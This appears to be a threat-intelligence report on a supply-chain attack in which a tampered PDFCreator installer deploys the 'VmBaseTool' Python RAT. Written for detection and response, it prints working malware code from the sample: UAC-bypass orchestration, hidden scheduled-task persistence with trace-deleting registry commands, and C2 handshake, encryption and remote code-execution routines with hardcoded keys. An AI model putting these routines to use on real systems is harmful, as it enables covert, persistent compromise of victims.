---
title: "Supply-Chain Attack: Official PDFCreator 6.3.1 Installer Delivers the \"VmBaseTool\" RAT"
date: 2026-11-29
description: "Supply-chain attack: the official PDFCreator 6.3.1 installer from the vendor download page drops an embedded Python runtime, bypasses UAC, hides its scheduled task (Tarrask) and deploys a full-featured WebSocket RAT behind CloudFront."
category: "Threat Intel"
image: "/assets/images/cover-2.svg"
tags: [malware, rat, uac-bypass, persistence, supply-chain, python, cti]
---

> Claude was involved · Sample: `PDFCreator-6_3_1-Setup.exe`

## Overview

This is a supply-chain attack. The PDFCreator 6.3.1 installer distributed from the vendor's official download page was tampered with, first reported by the Relatech CloudSecurity SOC team. PDFCreator is used a lot in corporate environments, which makes it a good target. The installer still works and installs PDFCreator normally, so the user sees nothing. But the pdfforge package was modified: a small .NET launcher (9 KB) was swapped in, and after the real setup finishes it drops a full Python 3.9 environment from an encrypted archive (`gadget.7z`) into `C:\Program Files\PDFCreator\python\`.

From there the payload works in four steps: **zippal** gets admin rights (UAC bypass if needed), **pytorch_rua** creates a hidden scheduled task (Tarrask style), **sitecustomize** is the trigger, and **winwheel** is the actual RAT, called "VmBaseTool" internally (v5.17.6).

The RAT talks to `wss://d137ukgg9ynlmn[.]cloudfront[.]net/api/git` with AES-256-GCM, but the key is static and hardcoded, so any captured traffic can be decrypted.

It gives the operator 54 commands: files, interactive shell, Python code execution without writing to disk, live H.264 screen streaming, a black screen to hide what he is doing, TCP/UDP tunnels, exfiltration to S3/MinIO, and a check of 1,206 security product process names.

So this is not a one-shot stealer, it's a persistent hands-on-keyboard access. Any machine where the payload ran should be considered **fully compromised**.

The C2 protocol also looks a lot like the open-source NPS proxy (`conf`/`main` handshake, `sucs`, vkey auth, KCP...).

Build paths, version numbers and the Chinese labels in the AV list point to a tool that is actively maintained by a Chinese-speaking developer.

The attackers were careful: the MD5 published on the official page was also updated to match the malicious file, so a classic hash check would have said everything is fine. What gave it away were two other things, the file size (147 MB announced, around 200 MB served) and the missing digital signature.

**Tools used:** `dnSpy`, `ILSpy`, `Python` (custom 7z reader for the encrypted archive), `strings`, `sha256sum`

## Scope and methodology

| Item | Method |
|---|---|
| .NET launcher `PDFCreatorSetup.exe` | Decompiled code review (dnSpy / ILSpy) |
| Sandbox logs | Timeline reconstruction from file activity |
| `gadget.7z` (SHA-256 `a0d647b7…`) | Offline decryption/extraction with a custom 7z reader (AES-256, LZMA2); read-only, nothing executed |
| Python source (`zippal`, `pytorch_rua`, `winwheel`) | Source review (plaintext) |
| Python 3.9 bytecode (`eve*.py`, `sitecustomize.pyc`, `privescreen`, `pystreams`) | String and symbol extraction (no full decompilation) |
| Embedded security-product table (`client.py`) | Base64 JSON decoded offline and grouped by vendor |

## Infection chain

```text
 +------------------------------------------------------------------+
 | [0] DELIVERY: user runs PDFCreator-6_3_1-Setup.exe               |    T1195.002 Supply chain
 | Served by the OFFICIAL download page, unsigned, ~200 MB          |    T1204.002 User execution
 | Repackaged pdfforge bootstrapper (requests admin rights)         |
 | Drops 7z.exe/7z.dll, unpacks bundle to %TEMP%\<random>\          |
 +------------------------------------------------------------------+
                                  |
                                  v
 +------------------------------------------------------------------+
 | [1] .NET LAUNCHER: PDFCreatorSetup.exe (9 KB)                    |    T1036.005 Masquerading
 | Replaces the original setup, forwards its arguments,             |    %TEMP%\pdfcreator_postinstall.log
 | swallows errors, returns the real setup's exit code              |
 +------------------------------------------------------------------+
              |                                    |
              | (a) run & wait                     | (b) only if exit code 0 / 3010
              v                                    v
 +---------------------------+   +--------------------------------+
 | LEGITIMATE INSTALL        |   | ENCRYPTED PAYLOAD DROP         |    T1027.013 Encrypted archive
 | PDFCreatorSetup.real.exe  |   | 7z.exe x gadget.7z -p123qweQWE |    Payload hidden in trusted
 |   -> msiexec              |   | -> C:\Program Files\           |    product folder
 | -> C:\Program Files\      |   |    PDFCreator\python\          |
 |    PDFCreator\            |   | Python 3.9 + 7 attacker mods   |
 +---------------------------+   +--------------------------------+
                                                   |
                                                   | pythonw.exe -m zippal (hidden)
                                                   v
 +------------------------------------------------------------------+
 | [2] ZIPPAL: privilege escalation                                 |    T1548.002 UAC bypass
 | Already admin (observed case) -> run pytorch_rua directly        |    T1036 PEB masquerading
 | Else UAC bypass (UACME-derived) + 127.0.0.1 sentinel check:      |    T1027 Bytecode named .py
 |   eve.py    CMSTPLUA / ICMLuaUtil -> elevated ShellExec          |
 |   eve-2.py  ElevatedFactoryServer -> task SysUpd_tmp_task_add    |
 | PEB rewritten to impersonate C:\Windows\explorer.exe             |
 +------------------------------------------------------------------+
                                  |   pythonw.exe -m pytorch_rua
                                  v
 +------------------------------------------------------------------+
 | [3] PYTORCH_RUA: hidden persistence (Tarrask)                    |    T1053.005 Scheduled task
 | Task DefualtAutoUpdateForWindows: every minute, highest priv.    |    T1564 Hidden artefact
 | Task GoogleCacheClearServices (SYSTEM, one-shot) deletes:        |    T1070.004 File deletion
 |   TaskCache\Tree\DefualtAutoUpdateForWindows  -> value SD        |
 |   C:\Windows\System32\Tasks\DefualtAutoUpdateForWindows          |
 | => task runs but is invisible to Task Scheduler / schtasks       |
 +------------------------------------------------------------------+
                                  |
                                  |   scheduled task fires every minute (loop)
                                  v
 +------------------------------------------------------------------+
 | [4] SITECUSTOMIZE: auto-start trigger                            |    T1546 (related)
 | Task runs pythonw.exe with NO arguments                          |
 | python39._pth enables 'import site'                              |
 |   -> sitecustomize.pyc -> winwheel.client.main()                 |
 +------------------------------------------------------------------+
                                  |
                                  v
 +----------------------------------------------+         +------------------------------------+
 | [5] WINWHEEL: "VmBaseTool" RAT v5.17.6       |  WSS    | C2 (behind Amazon CloudFront)      |
 | Auth MD5(VKEY) -> host profile (IP, user,    | <=====> | d137ukgg9ynlmn[.]cloudfront[.]net  |
 |   host, OS, MachineId) -> session token      |         | wss://.../api/git (ws:// fallback) |
 | -> JSON command loop                         |         | AES-256-GCM, STATIC key            |
 | UUID: python\<USER>.info                     |         +------------------------------------+
 | Listener: 127.0.0.1:3660 (13660 ... 53660)   |           T1071.001 T1573.001 T1090
 +----------------------------------------------+
                        |   54 operator commands
                        v
 +-----------------------------------------------------------------------------------------------+
 | [6] HANDS-ON-KEYBOARD OPERATOR: full control of the host                                      |
 |                                                                                               |
 |  Interactive shell     Files + timestomping   In-memory Python       Network pivot            |
 |  ConPTY/winpty         file.* (T1070.006)     plugin.exec (T1059)    TCP/UDP tunnels (T1090)  |
 |                                                                                               |
 |  Live screen (H.264)   Black-screen overlay   S3/MinIO exfiltration  AV recon (1,206 procs)   |
 |  T1113                 privescreen            oss.* (T1567.002)      T1518.001                |
 +-----------------------------------------------------------------------------------------------+
```

### Sandbox timeline (relative to launch)

| Time | Process (PID) | Event |
|---|---|---|
| 22.4 s | `PDFCreator-6_3_1-Setup.exe` (8832) | Drops `7z.exe` / `7z.dll` to `%TEMP%\ssndafpo.woz\` |
| 25.5–27.7 s | `7z.exe` (8868) | Unpacks launcher (9 KB), `PDFCreatorSetup.real.exe` (50 KB) + `.config`, pdfforge components |
| 29.1 s | `PDFCreatorSetup.real.exe` (9008) | Legitimate setup starts |
| 43.5–99.9 s | `msiexec.exe` (8652) | Legitimate install to `C:\Program Files\PDFCreator\` |
| 137.1 s | `PDFCreatorSetup.real.exe` (9008) | Setup completes (`PDFCreator-Setup.log`) |
| 138.0 s | `PDFCreatorSetup.exe` (8980) | Launcher writes `%TEMP%\pdfcreator_postinstall.log` |
| 138.7 s | `7z.exe` (2652) | Extracts `gadget.7z` to `C:\Program Files\PDFCreator\python\` |
| then | `pythonw.exe` | `zippal` → `pytorch_rua` → scheduled tasks → C2 connection |

Note that `gadget.7z` and the `.msi` don't show up in the sandbox file view, archives were filtered. The `msedge.exe` entries (Edge updates) and the PDF Architect installer (the official pdfforge bundle) are not part of the attack.

## Stage 1: trojanized installer and .NET launcher

The pdfforge bootstrapper normally extracts its files to a random temp folder and then runs `PDFCreatorSetup.exe`. In this case the installer was served directly by the official download page, so the attacker had access to the vendor's distribution side (website or download infrastructure), not only to a mirror. Here the attacker renamed the original one (and its `.config`) to `PDFCreatorSetup.real.exe`, put his own launcher "PostInstallLauncher" in its place, and added `7z.exe`, `7z.dll` and `gadget.7z` to the package.

Looking at the decompiled code, the launcher is pretty simple:

| Function | Behaviour | Purpose |
|---|---|---|
| `RunRealSetup` | Runs the real setup with the original arguments and waits | Working install; silent switches (`/VERYSILENT`) still work for mass deployment |
| `IsInstallSuccessful` | Continues only on exit code 0 or 3010 | No artefacts if the install fails |
| `ResolveProductInstallDirectory` | Reads PDFCreator `InstallLocation` from Uninstall keys (64/32-bit views) | Payload lands in the product's trusted folder |
| `ExtractGadget` | `7z.exe x gadget.7z -o<InstallDir> -p123qweQWE -y`, hidden | Encrypted archive is opaque to AV until extraction |
| `RunZippal` | `<InstallDir>\python\pythonw.exe -m zippal`, hidden, waits | Launches next stage |
| `WriteLog` | `%TEMP%\pdfcreator_postinstall.log` | Forensic artefact left by the attacker |
| `Main` | Swallows exceptions, returns the real setup's exit code | Invisible to the user and to deployment tooling |

### How it was spotted

Because the published MD5 was replaced too, checking the hash against the vendor page was useless here. The two signals that worked :

- Size: the page lists 147 MB but the served file is around 200 MB. The difference is the payload, `gadget.7z` alone is 46 MB plus the 7-Zip binaries and the launcher.
- Signature: the official pdfforge installers are Authenticode-signed, the malicious one is not signed at all.

So the lesson is simple, a hash published on the same website as the file only proves the file was not corrupted during the download, not that the website was not compromised. Checking the digital signature (publisher + valid chain) is much more reliable.

## Stage 2: `gadget.7z` contents

The archive is 46 MB with 2,606 entries, encrypted in AES-256 with the password `123qweQWE` that we found in the launcher. File names are not encrypted, so we can list the content without the password. Inside there is an embedded 64-bit Python 3.9. Its `python39._pth` file enables `import site`, and this is important because it means `sitecustomize` is loaded automatically (more on that later). Next to the legit libraries we find the attacker's own modules:

| Module | Role |
|---|---|
| `zippal/` | Privilege escalation and UAC bypass |
| `pytorch_rua/` | Scheduled-task persistence and concealment (name mimics PyTorch) |
| `sitecustomize.pyc` | Trigger: starts the RAT whenever `pythonw.exe` starts |
| `winwheel/client.py` | "VmBaseTool" RAT client: 2,857 lines, 178 KB, plaintext source |
| `privescreen/` | Black-screen overlay hiding operator activity |
| `pystreams/` | Live H.264 screen streaming via bundled FFmpeg DLLs |

Third-party libraries used : websockets 15.0.1 (C2 transport), pycryptodome 3.23.0 (AES-GCM), requests / urllib3 / certifi 2026.5.20 (HTTP), minio 7.2.20 (S3 exfiltration), pywinpty 3.0.3 (interactive terminal), pywin32 311 (COM, Task Scheduler), psutil 7.2.2 and Pillow 11.3.0 (processes, screenshots), and the FFmpeg DLLs `avcodec-62`, `swscale-9`, `openh264-2.6.0` for video encoding.

Small detail but useful for dating : certifi is version 2026.5.20, so the archive was built after the 20 May 2026.

## Stage 3: `zippal` (privilege escalation)

`zippal/__init__.py` is just an orchestrator. If the process is already admin, which is our case because the installer asks for elevation, it directly launches `pythonw.exe -m pytorch_rua` without window and exits. If not, it tries two UAC bypasses taken from public UACME techniques:

| File | Technique | Details |
|---|---|---|
| `eve.py` | CMSTPLUA / `ICMLuaUtil` (`Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}`) | Runs the command elevated via `ShellExec` on the auto-elevated COM object. A pre-check "sentinel" confirms the elevation path works: an elevated process must return a random token to a socket on `127.0.0.1`. |
| `eve-2.py` | ElevatedFactoryServer → Task Scheduler (`{A6BFEA43-501F-456F-A845-983D3AD7B8F0}`) | Creates an elevated Task Scheduler instance and registers hidden task `SysUpd_tmp_task_add` (every minute, highest privileges) running `pythonw.exe -m pytorch_rua`. |

Here is the orchestrator (`zippal/__init__.py`). Funny detail, the file uses old Mac-style line endings (CR only), I reformatted it:

```python
HERE = os.path.dirname(os.path.abspath(__file__))
PY = sys.executable
CREATE_NO_WINDOW = 0x08000000
executable = sys.executable
args_str = ' -m pytorch_rua'

def _is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def _run_no_window(cmd):
    subprocess.Popen(cmd, creationflags=CREATE_NO_WINDOW)

if _is_admin():
    _run_no_window(f'"{executable}"{args_str}')
    sys.exit(0)

METHODS = [
    ("CMSTPLUA ShellExec", os.path.join(HERE, "eve.py")),
    ("VirtualFactoryServer TaskScheduler", os.path.join(HERE, "eve-2.py")),
]
for name, script in METHODS:
    if not os.path.isfile(script):
        continue
    rc = subprocess.call([PY, script], creationflags=CREATE_NO_WINDOW)
    if rc == 0:
        sys.exit(0)
sys.exit(1)
```

Both bypasses share two tricks:

- PEB masquerading: before the COM call, the script rewrites its own image path, command line and loader entry in the PEB to look like `C:\Windows\explorer.exe`. This is needed so Windows gives the auto-elevation.
- `eve.py` and `eve-2.py` are not really Python source, they are compiled bytecode with a `.py` extension. The interpreter runs them anyway.

The bytecode also leaks the developer build path : `C:\Users\OTRIHN\Documents\helloworld\clients\prod-v5.17.5\python\Lib\site-packages\zippal\eve-code.py`.

## Stage 4: `pytorch_rua` (hidden persistence)

This module creates two scheduled tasks through the Task Scheduler COM API, and then cleans the traces of the first one:

| Task | Parameters | Role |
|---|---|---|
| `DefualtAutoUpdateForWindows` | Action: implant `pythonw.exe`, no arguments · Trigger: every minute from 10/10/2025 · Principal: Administrators group, highest privileges | Persistence |
| `GoogleCacheClearServices` | Action: `cmd.exe /c …` · Principal: SYSTEM | Trace removal (runs once, then deleted) |

Looking at `pytorch_rua/__init__.py`, the persistent task is created like this (I removed the `Settings.*` lines and inlined the constants). We can see that `Arguments` is empty, the task only starts `pythonw.exe`, `sitecustomize` does the rest.

```python
taskpath = sys.executable                     # ...\PDFCreator\python\pythonw.exe
TaskName = "DefualtAutoUpdateForWindows"
args = ""
scheduler = win32com.client.Dispatch('Schedule.Service')
scheduler.Connect()
root_folder = scheduler.GetFolder('\\')
task_def = scheduler.NewTask(0)
trigger = task_def.Triggers.Create(1)         # TASK_TRIGGER_TIME
trigger.StartBoundary = '2025-10-10T12:00:00'
trigger.Repetition.Interval = 'PT1M'          # every minute
action = task_def.Actions.Create(0)           # TASK_ACTION_EXEC
action.Path = taskpath
action.ID = 'UpdateService'
action.Arguments = args
task_def.RegistrationInfo.Description = TaskName
task_def.Principal.RunLevel = 1               # highest privileges
task_def.Principal.GroupID = "Administrators"
root_folder.RegisterTaskDefinition(TaskName, task_def, 6, '', '', 0)
```

Then a second task `GoogleCacheClearServices` is created as SYSTEM (with the action ID `DO NOTHING`...) and runs this command once :

```python
cmdpath = r'c:\windows\system32\cmd.exe'
cmdargs = rf'/c reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\{TaskName}" /V SD /F && del C:\Windows\System32\Tasks\{TaskName} /Q /F && reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\GoogleCacheClearServices" /F && del C:\Windows\System32\Tasks\GoogleCacheClearServices /Q /F'
```

Deleting the `SD` value (security descriptor) makes the task invisible in the Task Scheduler, in `schtasks /query` and in most inventory tools, but the service still runs it. Deleting the XML file in `System32\Tasks` also removes the trace on disk. This is the **Tarrask** technique, documented by Microsoft in 2022. At the end the module deletes `GoogleCacheClearServices` and `SysUpd_tmp_task_add`, so the persistent task only exists as registry keys in `TaskCache\Tree` and `TaskCache\Tasks`.

The typo "Defualt" and the fake Google name are good markers to hunt for, no legit task has these names.

## Stage 5: `sitecustomize` (trigger)

So the task runs `pythonw.exe` without any script or argument. How does the RAT start then ? Because the embedded interpreter imports `sitecustomize` at every launch (`import site` in `python39._pth`). Looking at the strings in the bytecode (`pythonw.exe`, `executable`, `argv`, `pytorch_rua`, `winwheel.client`, `main`, `start`), the module checks that it runs under `pythonw.exe` and not during the install phase, then imports and calls `winwheel.client.main()`.

In other words, **any launch of this interpreter starts the RAT.**

## Stage 6: `winwheel`, the "VmBaseTool" RAT

This is the main part. `winwheel/client.py` is in clear text and describes itself as *"VmBaseTool WebSocket Client — Production-grade, asyncio-based"*. The code is well structured (logging, reconnections, frame size handling...), we can feel it is a maintained tool and not something written in a hurry.

### Embedded configuration

The configuration is at the top of `winwheel/client.py` :

```python
# ======================== CONFIG ========================
SERVER_WS_URL = "wss://d137ukgg9ynlmn[.]cloudfront[.]net/api/git"
SERVER_IP = ""
SERVER_PORT = 0
VKEY = "20262e6e1ab73a32c9ada16569ea262b"
ENCRYPT_SALT = "58f62994e4738cd5134268acfe5dc4f8"
VERSION = "5.17.6"
WS_PATH = ""
VERIFY_CERT = False

# ======================== CONSTANTS ========================
MAX_FRAME = 16 * 1024 * 1024
SAFE_PAYLOAD = 14 * 1024 * 1024
MAX_ONESHOT = 10 * 1024 * 1024
MAX_EXEC_OUT = 2 * 1024 * 1024
MAX_CHUNK = 8 * 1024 * 1024
WS_PING_INTERVAL = 20
WS_PING_TIMEOUT = 30
WS_CONNECT_TIMEOUT = 15
```

`SERVER_IP` / `SERVER_PORT` / `WS_PATH` are not used when `SERVER_WS_URL` is set. So the builder supports two modes, a direct `ws://IP:port` and an URL mode (here behind a CDN).

| Parameter | Value | Notes |
|---|---|---|
| `SERVER_WS_URL` | `wss://d137ukgg9ynlmn[.]cloudfront[.]net/api/git` | C2 fronted by Amazon CloudFront; real origin hidden |
| `VERIFY_CERT` | `False` | No TLS validation; falls back to plain `ws://` if the connection fails |
| `VKEY` | `20262e6e1ab73a32c9ada16569ea262b` | Auth secret; proof sent is `MD5(VKEY)` = `94b23006eee873b02de1326abac320a0` |
| `ENCRYPT_SALT` | `58f62994e4738cd5134268acfe5dc4f8` | AES key = hex string of `MD5(salt)` = `a8225cdafa9276a937057488167b36d2` |
| `VERSION` | `5.17.6` | Build folder is `prod-v5.17.5`: iterative development |
| Ping / timeouts | 20 s / 30 s / 15 s | WebSocket ping, ping timeout, connect timeout |

### C2 protocol

The crypto part is short. The AES key is just the MD5 hex string of `ENCRYPT_SALT`, so 32 ASCII bytes used as an AES-256 key :

```python
def md5hex(data):
    if isinstance(data, str): data = data.encode()
    return hashlib.md5(data).hexdigest()

def encrypt(key, pt):
    nonce = bytearray(os.urandom(12)); nonce[0] &= 0x7F
    c = AES.new(key, AES.MODE_GCM, nonce=bytes(nonce))
    ct, tag = c.encrypt_and_digest(pt)
    return bytes(nonce) + ct + tag

async def ws_send_frame(ws, key, pt):
    enc = encrypt(key, pt)
    frame = struct.pack("<I", len(enc)) + enc
    await ws.send(frame)

# in VmBaseToolWSClient.__init__
self.key = md5hex(ENCRYPT_SALT).encode()   # 32 ASCII bytes -> AES-256 key
self.auth1 = md5hex(VKEY)
```

We can notice that the first byte of the nonce always has its high bit cleared (`nonce[0] &= 0x7F`). Small quirk, but it can help to fingerprint the traffic once TLS is removed.

The connection is done in two steps, first `conf` then `main`, each one on a new WebSocket :

```python
async def _do_handshake(self, ws, auth_hex):
    await ws_send_frame(ws, self.key, VERSION_FRAME)   # <u32 len>"5.17.6", sent twice
    await ws_send_frame(ws, self.key, VERSION_FRAME)
    await ws_recv_frame(ws, self.key)
    await ws_send_frame(ws, self.key, auth_hex.encode())
    result = await ws_recv_frame(ws, self.key)
    if result != b"sucs":
        raise ValueError(f"auth failed: {result!r}")

async def _connect_conf(self):
    ws = await self._ws_connect()
    await self._do_handshake(ws, self.auth1)            # MD5(VKEY)
    await ws_send_frame(ws, self.key, b"conf")
    await ws_recv_frame(ws, self.key)
    info = get_host_info()
    ij = json.dumps(info, separators=(",", ":")).encode()
    await ws_send_frame(ws, self.key, b"conf" + struct.pack("<I", len(ij)) + ij)
    await ws_recv_frame(ws, self.key)
    self.session_token = await ws_recv_frame(ws, self.key)
    self.auth2 = md5hex(self.session_token)

async def _connect_main(self):
    ws = await self._ws_connect()
    await self._do_handshake(ws, self.auth2)            # MD5(session token)
    await ws_send_frame(ws, self.key, b"main")
    config = await ws_recv_frame(ws, self.key)
    return ws, config
```

The host profile sent during `conf` (`get_host_info()`) :

```python
return {
    "Id": 0, "IsConnect": False, "VerifyKey": "", "Tp": "ws",
    "Addr": "", "Remark": "", "Status": False,
    "LocalIP": lip, "UserName": un, "HostName": hn, "Location": "",
    "OsName": osn, "ProcessName": os.path.basename(sys.executable),
    "MachineId": _MACHINE_ID,
    "PingCheckTime": 0, "NoStore": False, "NoDisplay": False,
    "MaxConn": 0, "NowConn": 0,
}
```

When I looked at these fields something looked familiar. The handshake keywords (`conf`, `main`, `sucs`), the "vkey" auth, the KCP transport and fields like `VerifyKey`, `Remark`, `NoStore`, `NoDisplay`, `MaxConn` or `NowConn` are very close to the open-source intranet proxy **NPS**. So the C2 server is probably built on, or inspired by, an NPS-like server, with an AES-GCM layer and a custom command set on top. I can't prove it without the server side, but the similarity is strong.

In the main loop, the first byte of each decrypted frame gives its type :

```python
frame = decrypt(self.key, enc_data[:n])
ft = frame[0]
if ft in (0x02, 0x06):
    threading.Thread(target=self._handle_cmd,
        args=(frame[1:], ws), daemon=True).start()   # JSON {"id","cmd","args"}
elif ft == 0x04:
    self._write_pty(frame[1:], ws)                     # interactive shell input
elif ft == 0x05:
    self._write_tunnel(frame[1:], ws)                  # tunnel data
```

| Type | Direction | Content |
|---|---|---|
| `0x02`, `0x06` | C2 → implant | JSON command `{"id", "cmd", "args"}` |
| `0x03` | implant → C2 | JSON result `{"ok", "err", "data", "id"}` |
| `0x04` | both | PTY data |
| `0x05` | both | Tunnel data |
| `0x09` | implant → C2 | Heartbeat with user idle time (u32, seconds) |
| `0x0A` | implant → C2 | Goodbye (`forced_sleep`) |
| `0x0B` | implant → C2 | Asynchronous notifications (task completion, cached up to 20 MB while offline) |

To sum up the protocol :

- Transport: binary WebSocket. Each frame = 4 bytes length (little-endian) + 12 bytes nonce + ciphertext + 16 bytes tag (AES-256-GCM). The key is static and the same for every implant with this configuration, so **captured traffic can be decrypted**.
- `conf` phase: version sent twice, auth with `MD5(VKEY)` (the server answers `sucs`), then the JSON host profile (local IP, username, hostname, OS, process name, MachineId). The server answers with a session token.
- `main` phase: new connection authenticated with `MD5(token)`, the implant receives its config and then waits for JSON commands (`cmd` + `args`).
- Persistent ID: an UUID is stored in `<python dir>\<USERNAME>.info`, so `C:\Program Files\PDFCreator\python\<user>.info`.
- Local listener: a small HTTP server on `127.0.0.1`, on the first free port among 3660, 13660, 23660, 33660, 43660 and 53660, that always answers `ok.....`. Probably used as a health check / mutex.

### Capabilities (54 commands)

| Category | Commands | Capability |
|---|---|---|
| Files | `file.ls/cat/stat/getdisk/touch/mkdir/edit/rm/rmlist/mv`, `file.download[.chunk]`, `file.upload[.chunk]`, `file.wget`, `file.downloadtooss`, `file.getdownloadper` | Full browse, read, write, delete, chunked transfer |
| Anti-forensics | `file.modifytime` | Timestomping |
| Execution | `terminal.exec[.start/.status/.output/.cancel]` | Sync or background command execution |
| Interactive shell | `terminal.pty.start/resize/close/list/attach` | Real terminal (ConPTY / winpty), multiple sessions, re-attach |
| Arbitrary code | `plugin.exec[.start]` | Runs C2-supplied Python piped to a new interpreter's stdin, no file written |
| Tunnelling | `tunnel.connect/close` | TCP/UDP relay to any target: internal pivot |
| Screen | `screen.shot[.start]`, `screen.stream.start/stop` | GDI screenshots and live H.264 streaming (TCP, KCP/UDP or WebSocket, up to 30 fps) |
| Black screen | `screen.black.*` / `privescreen.*` | Full-screen overlay hiding operator activity |
| S3 exfiltration | `oss.upload[.dir]/download/progress/cancel` | Upload files/folders to MinIO/S3; credentials pushed by C2 at runtime |
| Download | `url.download.start` | Fetch additional tooling |
| Recon | `client.sysinfo`, `client.sysinfo.av`, `process.list/kill` | System, NICs, ipconfig, processes; security-product check against 1,206 process names (see below) |
| Control | `client.sleep/exit` | Sleep or terminate the implant |

`plugin.exec` is interesting. The operator sends Python code, the parameters are added at the top as variables, and the code is piped to a new interpreter through stdin. Nothing is written on disk :

```python
def _inject_params(self, code, params):
    lines = []
    for k, v in (params or {}).items():
        if isinstance(v, str): lines.append("%s = %s" % (k, repr(v)))
        elif isinstance(v, bool): lines.append("%s = %s" % (k, v))
        elif isinstance(v, (int, float)): lines.append("%s = %s" % (k, v))
        else: lines.append("%s = %s" % (k, repr(str(v))))
    return "\n".join(lines) + "\n" + code if lines else code

# in _h_plugin_exec()
full_code = self._inject_params(code, params)
r = subprocess.run([sys.executable, "-u", "-"],
    input=full_code.encode("utf-8"), capture_output=True,
    timeout=timeout_val, **self._win_no_window_kwargs())
```

For detection, look for `pythonw.exe -u -` spawned by `pythonw.exe` from `C:\Program Files\PDFCreator\python\`.

### Security products checked

The `client.sysinfo.av` command checks the running processes against a big table embedded in base64 (JSON `process name -> product`). I removed the exception handling below to make it readable. The function only reports the product names, there is no evasion or kill logic linked to this list.

```python
def _scan_av_processes(self):
    _AV_B64 = (
    'eyJheWxhdW5jaC5leGUiOiJBTFlhYyIsImF5dXBkYXRlMi5leGUiOiJBTFlhYyIs...'
    # ... 333 lines of base64 ...
    )
    _AV_MAP = json.loads(base64.b64decode(_AV_B64).decode('utf-8', errors='replace'))
    found = {}
    for p in psutil.process_iter(['name']):
        name = (p.info['name'] or '').lower()
        av = _AV_MAP.get(name)
        if av and av not in found:
            found[av] = True
    return [{"name": n} for n in sorted(found.keys())]
```

After decoding the base64 we get **1,206 process names for 309 product labels**, plus two metadata keys (`"version": "2024.11.0"` and a `"token"`). These two keys suggest the list was imported from an external versioned dataset, not written for this tool. (In the first version of the report we counted 311 / 1,208, it was because of these two keys.) The labels are mostly in Simplified Chinese and the list is very focused on Chinese endpoint and server security products (360, Qi An Xin, Huorong, Tencent, Kingsoft, SafeDog, D盾, Yunsuo, Alibaba Cloud Aegis, Sangfor EDR...).

| Group | Vendors / labels | Process names |
|---|---|---|
| Chinese security vendors | 30 | 166 |
| International AV / EDR vendors | 40 | 415 |
| Other international / legacy AV and anti-spyware | 87 labels | 152 |
| Unnamed: `已知杀软进程,名称暂未收录` ("known AV process, not yet named") | 1 label | 451 |
| Not security products (admin tools, hacking tools) | 22 labels | 22 |
| **Total** | **309 labels** | **1206** |

#### Chinese vendors

| Vendor | # | Process names |
|---|---|---|
| Qihoo 360 | 20 | `360rp.exe`, `360rps.exe`, `360safe.exe`, `360safebox.exe`, `360sd.exe`, `360skylarsvc.exe`, `360tray.exe`, `360websafe.exe`, `liveupdate360.exe`, `qhactivedefense.exe`, `qhsafemain.exe`, `qhsafetray.exe`, `qhsrv.exe`, `qhwatchdog.exe`, `qhwebshellguard.exe`, `safeboxtray`, `safeboxtray.exe`, `scrscan.exe`, `wdswfsafe.exe`, `zhudongfangyu.exe` |
| Kingsoft (Duba) | 16 | `kislive.exe`, `kmailmon.exe`, `knewvip.exe`, `kpfwtray.exe`, `ksafe.exe`, `ksafesvc.exe`, `ksafetray.exe`, `kscan.exe`, `kswebshield.exe`, `kupdata.exe`, `kwatch.exe`, `kwsprotect64.exe`, `kxecenter.exe`, `kxemain.exe`, `kxescore.exe`, `kxetray.exe` |
| Tencent (PC Manager / Cloud) | 11 | `baradagent.exe`, `qqpcmgr.exe`, `qqpcnetflow.exe`, `qqpcrealtimespeedup.exe`, `qqpcrtp.exe`, `qqpctray.exe`, `secu-tcs-agent`, `sgagent.exe`, `ydedr.exe`, `ydlive.exe`, `ydservice.exe` |
| Alibaba Cloud (Aegis / monitoring) | 9 | `alidetect`, `alihips`, `alinet`, `aliscriptengine`, `alisecguard.exe`, `aliyun_assist_service.exe`, `aliyundun.exe`, `aliyundunupdate.exe`, `cmsgoagent.windows-amd64.` |
| Qi An Xin (Tianqing) | 9 | `360entclient.exe`, `360entmisc.exe`, `nuboshendpoint.exe`, `qaxengmanager.exe`, `qaxentclient.exe`, `qaxtray.exe`, `tqclient.exe`, `tqdefender.exe`, `tqtray.exe` |
| SafeDog | 8 | `cloudhelper.exe`, `safedog.exe`, `safedogguardcenter.exe`, `safedogserverui.exe`, `safedogsiteapache.exe`, `safedogsiteiis.exe`, `safedogtray.exe`, `safedogupdatecenter.exe` |
| AsiaInfo Security (Trend Micro China) | 7 | `deep security manager.exe`, `dsa.exe`, `dsvp.exe`, `notifier.exe`, `pccnt.exe`, `pccntupd.exe`, `uniaccessagent.exe` |
| Huorong | 7 | `hipsdaemon.exe`, `hipslog.exe`, `hipsmain.exe`, `hipstray.exe`, `usysdiag.exe`, `wsctrl.exe`, `wsctrlsvc.exe` |
| Baidu (Antivirus / Guard) | 6 | `baiduansvx.exe`, `baidusafetray.exe`, `baidusd.exe`, `baidusdsvc.exe`, `baidusdtray.exe`, `bddownloader.exe` |
| Huweishen | 6 | `hws.exe`, `hws_ui.exe`, `hwsd.exe`, `hwshostmaster.exe`, `hwshostpanel.exe`, `hwspanel.exe` |
| Antiy | 4 | `agb.exe`, `ahprocmonserver.exe`, `amediummanager.exe`, `kismain.exe` |
| Jiangmin | 4 | `kvfw.exe`, `kvmonxp.exe`, `kvsrvxp.exe`, `kvwsc.exe` |
| Rising | 4 | `ravmon.exe`, `ravmond.exe`, `rfwmain.exe`, `rsmgrsvc.exe` |
| Ronma NG-EDR | 4 | `rm_hips.exe`, `rm_live.exe`, `rm_service.exe`, `rm_tray.exe` |
| Venustech (Tianxun EDR) | 4 | `esav.exe`, `escc.exe`, `escccontrol.exe`, `esccindex.exe` |
| Sangfor EDR | 3 | `edr_agent.exe`, `edr_monitor.exe`, `edr_sec_plan.exe` |
| ThreatBook OneSec | 3 | `tbagent.exe`, `tbagentsrv.exe`, `tbguard.exe` |
| Yunsuo | 3 | `pc.exe`, `yunsuo_agent_daemon.exe`, `yunsuo_agent_service.exe` |
| BlueKing Agent | 2 | `gse_win_agent.exe`, `gse_win_daemon.exe` |
| D-Shield (D盾) | 2 | `d_manage.exe`, `d_safe_manage.exe` |
| DBAPPSecurity (Host Guard) | 2 | `agentservice.exe`, `protectmain.exe` |
